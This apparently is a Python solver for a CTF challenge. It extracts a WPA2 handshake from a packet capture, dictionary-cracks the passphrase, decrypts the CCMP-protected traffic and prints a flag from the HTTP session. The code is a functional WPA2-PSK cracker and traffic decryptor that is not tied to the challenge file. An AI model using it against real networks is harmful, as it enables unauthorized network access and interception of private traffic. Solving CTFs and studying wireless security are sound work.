#!/usr/bin/env python3
"""Self-contained solver for the 'handshake' CTF challenge.

Start to finish, no external tools required (only Python's stdlib + the
`cryptography` package):

  1. Parse the WPA2 4-way handshake out of handshake.pcap.
  2. Crack the PSK against wordlist.txt (PBKDF2 + PRF-512 + HMAC-SHA1 MIC).
  3. Derive the pairwise keys and decrypt the CCMP-protected data frames.
  4. Reassemble the TCP streams and print the HTTP response containing the flag.
"""
import struct
import hmac
import hashlib
from cryptography.hazmat.primitives.ciphers.aead import AESCCM

PCAP = "handshake.pcap"
WORDLIST = "wordlist.txt"


# --------------------------------------------------------------------------- #
# pcap parsing
# --------------------------------------------------------------------------- #
def read_pcap(path):
    data = open(path, "rb").read()
    if data[:4] not in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4"):
        raise SystemExit("not a classic pcap file")
    end = "<" if data[:4] == b"\xd4\xc3\xb2\xa1" else ">"
    off, frames = 24, []
    while off + 16 <= len(data):
        _, _, incl, _ = struct.unpack(end + "IIII", data[off:off + 16])
        off += 16
        frames.append(data[off:off + incl])
        off += incl
    return frames


def strip_radiotap(frame):
    rtlen = struct.unpack("<H", frame[2:4])[0]
    return frame[rtlen:]


def parse_dot11(mac):
    """Return a dict with the fields we care about, or None if not 802.11 data."""
    fc0, fc1 = mac[0], mac[1]
    if ((fc0 >> 2) & 3) != 2:                 # type 2 == Data
        return None
    subtype = (fc0 >> 4) & 0xF
    hdrlen = 24 + (2 if subtype & 0x08 else 0)  # +2 for the QoS Control field
    return {
        "fc0": fc0, "fc1": fc1,
        "protected": bool(fc1 & 0x40),
        "a1": mac[4:10], "a2": mac[10:16], "a3": mac[16:22],
        "sc": mac[22:24],
        "hdrlen": hdrlen,
        "body": mac[hdrlen:],
    }


# --------------------------------------------------------------------------- #
# WPA2 key hierarchy
# --------------------------------------------------------------------------- #
def prf512(pmk, label, data):
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]


def find_handshake(frames):
    """Pull the EAPOL-Key messages (SSID comes from the beacon) out of the capture."""
    ssid = None
    eapols = {}  # message number -> dict
    for frame in frames:
        mac = strip_radiotap(frame)
        fc0 = mac[0]
        ftype = (fc0 >> 2) & 3
        subtype = (fc0 >> 4) & 0xF

        # Beacon / Probe Response carry the SSID element.
        if ssid is None and ftype == 0 and subtype in (8, 5):
            ies = mac[36:]  # after the 24B header + 12B fixed mgmt fields
            p = 0
            while p + 2 <= len(ies):
                eid, elen = ies[p], ies[p + 1]
                if eid == 0 and elen > 0:
                    ssid = ies[p + 2:p + 2 + elen]
                    break
                p += 2 + elen

        # Data frames carrying 802.1X (LLC/SNAP ethertype 0x888e).
        if ftype == 2:
            d = parse_dot11(mac)
            if not d:
                continue
            body = d["body"]
            if len(body) < 8 or body[:6] != b"\xaa\xaa\x03\x00\x00\x00" or body[6:8] != b"\x88\x8e":
                continue
            eapol = body[8:]  # 802.1X: version, type, len, ...
            if eapol[1] != 3:  # EAPOL type 3 == Key
                continue
            key_info = struct.unpack(">H", eapol[5:7])[0]
            nonce = eapol[17:49]
            mic = eapol[81:97]
            # Classify by the Key Information flags.
            mic_set = bool(key_info & 0x0100)
            ack_set = bool(key_info & 0x0080)
            install = bool(key_info & 0x0040)
            if ack_set and not mic_set:
                msg = 1
            elif mic_set and not ack_set and not install:
                msg = 2 if 2 not in eapols else 4
            elif install:
                msg = 3
            else:
                msg = 4
            eapols[msg] = {
                "anonce_or_snonce": nonce,
                "mic": mic,
                "eapol": eapol,
                "a1": d["a1"], "a2": d["a2"],
            }
    return ssid, eapols


def crack(ssid, hs, wordlist):
    aa = hs[1]["a2"]           # M1 is AP -> STA, so A2 is the AP (authenticator)
    spa = hs[2]["a2"]          # M2 is STA -> AP, so A2 is the station (supplicant)
    anonce = hs[1]["anonce_or_snonce"]
    snonce = hs[2]["anonce_or_snonce"]
    b = (min(aa, spa) + max(aa, spa) + min(anonce, snonce) + max(anonce, snonce))

    m2 = bytearray(hs[2]["eapol"])
    target_mic = bytes(m2[81:97])
    m2[81:97] = b"\x00" * 16          # MIC field is zeroed for the computation
    m2 = bytes(m2)

    for line in open(wordlist):
        pw = line.strip()
        if not pw:
            continue
        pmk = hashlib.pbkdf2_hmac("sha1", pw.encode(), ssid, 4096, 32)
        ptk = prf512(pmk, b"Pairwise key expansion", b)
        if hmac.new(ptk[:16], m2, hashlib.sha1).digest()[:16] == target_mic:
            return pw, ptk
    raise SystemExit("passphrase not found in wordlist")


# --------------------------------------------------------------------------- #
# CCMP decryption
# --------------------------------------------------------------------------- #
def ccmp_decrypt(mac, tk):
    d = parse_dot11(mac)
    if not d or not d["protected"]:
        return None
    body, a1, a2, a3, sc = d["body"], d["a1"], d["a2"], d["a3"], d["sc"]
    ccmp, ct = body[:8], body[8:]
    pn = bytes([ccmp[0], ccmp[1], ccmp[4], ccmp[5], ccmp[6], ccmp[7]])
    nonce = b"\x00" + a2 + pn
    aad = bytes([d["fc0"], (d["fc1"] & 0xC7) | 0x40]) + a1 + a2 + a3 + sc
    try:
        return AESCCM(tk, tag_length=8).decrypt(nonce, ct, aad)
    except Exception:
        return None


def reassemble(frames, tk):
    streams = {}  # (src, dst, sport, dport) -> {seq: payload}
    for frame in frames:
        pt = ccmp_decrypt(strip_radiotap(frame), tk)
        if not pt or pt[:6] != b"\xaa\xaa\x03\x00\x00\x00" or pt[6:8] != b"\x08\x00":
            continue
        ip = pt[8:]
        ihl = (ip[0] & 0x0F) * 4
        if ip[9] != 6:  # TCP only
            continue
        total = struct.unpack(">H", ip[2:4])[0]
        src = ".".join(map(str, ip[12:16]))
        dst = ".".join(map(str, ip[16:20]))
        tcp = ip[ihl:total]
        sport, dport = struct.unpack(">HH", tcp[0:4])
        seq = struct.unpack(">I", tcp[4:8])[0]
        payload = tcp[(tcp[12] >> 4) * 4:]
        if payload:
            streams.setdefault((src, dst, sport, dport), {})[seq] = payload
    return {k: b"".join(v[s] for s in sorted(v)) for k, v in streams.items()}


# --------------------------------------------------------------------------- #
def main():
    frames = read_pcap(PCAP)

    ssid, hs = find_handshake(frames)
    print(f"[*] SSID: {ssid.decode()}")
    for n in (1, 2, 3, 4):
        if n not in hs:
            raise SystemExit(f"handshake message {n} not found")

    passphrase, ptk = crack(ssid, hs, WORDLIST)
    tk = ptk[32:48]
    print(f"[+] Passphrase: {passphrase}")
    print(f"[+] PMK/PTK recovered, TK = {tk.hex()}")

    streams = reassemble(frames, tk)
    flag = None
    for (src, dst, sp, dp), data in streams.items():
        if dp == 80 or sp == 80:  # the plaintext HTTP session
            print(f"\n[*] {src}:{sp} -> {dst}:{dp}")
            print(data.decode("latin1").strip())
            if b"FLAG=" in data:
                flag = data.split(b"FLAG=", 1)[1].split()[0].decode()

    if flag:
        print(f"\n[+] FLAG: {flag}")
    else:
        raise SystemExit("flag not found")


if __name__ == "__main__":
    main()
